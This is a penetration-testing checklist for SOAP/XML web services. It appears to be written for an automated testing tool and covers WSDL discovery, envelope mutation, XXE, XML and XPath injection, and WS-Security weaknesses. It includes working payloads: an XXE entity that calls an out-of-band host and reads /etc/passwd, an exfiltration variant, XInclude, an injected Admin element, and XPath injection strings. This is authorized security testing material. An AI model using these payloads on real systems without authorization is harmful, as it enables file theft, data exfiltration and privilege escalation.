# SOAP/XML and XXE — advanced testing

## SOAP service discovery
1. ?wsdl, ?wsdl=0, ?singleWsdl, /services/, /ws/, /axis2/services, /juddi, /wsdl in HTML.
2. WSDL reading: targetNamespace, wsdl:operation (name + soapAction), input/output elements,
   soap:address location (real endpoint, sometimes an internal host).
3. Fragmented WSDL: follow wsdl:import/xsd:import (GET replay of each import).
4. Without a WSDL: probe common operations (GetVersion, Ping), with verbose error envelopes helping.

## Envelope and mutations
- Content-Type: text/xml; charset=utf-8 + SOAPAction: "<action>" header (quotes matter in .NET).
- Mutations in replay_request: missing parameter, wrong type (string where an int is expected),
  swapped namespace, altered prefix, body of another operation with the original's SOAPAction
  (spoofing).
- Versioning: soapenv vs SOAP-ENV vs soap namespace 1.1/1.2 — permissive parsers.

## XXE (sensitive — only with explicit authorization)
1. Prologue in the envelope:
   `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://YOUR-OAST/xxe">]>` and use
   `&xxe;` in a string parameter.
2. Interaction on Collaborator/OAST = external parser processed = high flag_flow.
3. Variants: SYSTEM file:///etc/passwd (lab), exfil via HTTP param (`?d=&xxe;` — needs a wrapper),
   XInclude (`<xi:include href="...">`) when DOCTYPE is blocked, SOAP param as an external URL in
   <xsd:schemaLocation>.
4. Expected defenses: a blocked XXE responds with a DOCTYPE/external entity error — record it as
   remediated when blocked.

## Injection inside XML
1. XML-in-XML parameter: value `x</Elem><Admin>true</Admin><Elem>` — sibling element injected into
   the real request (proof: response with a new privilege/data).
2. XPath injection: `'] | //* | //*[` or `'] or '1'='1` in fields queried with XPath.
3. SQL/XSS in SOAP parameters — XML does not protect; the backend decides.

## WS-Security
- Envelope without <wsse:Security> accepted (timestamp, signature, username token) = finding.
- UsernameToken with the password in cleartext (PasswordText) instead of digest.
- Expired timestamp accepted (replay of an old envelope).

## SOAP errors
- faultstring with stack, SQL, path, framework version = info disclosure (low/medium flag_flow).
- Fault difference between valid/invalid user = enumeration.
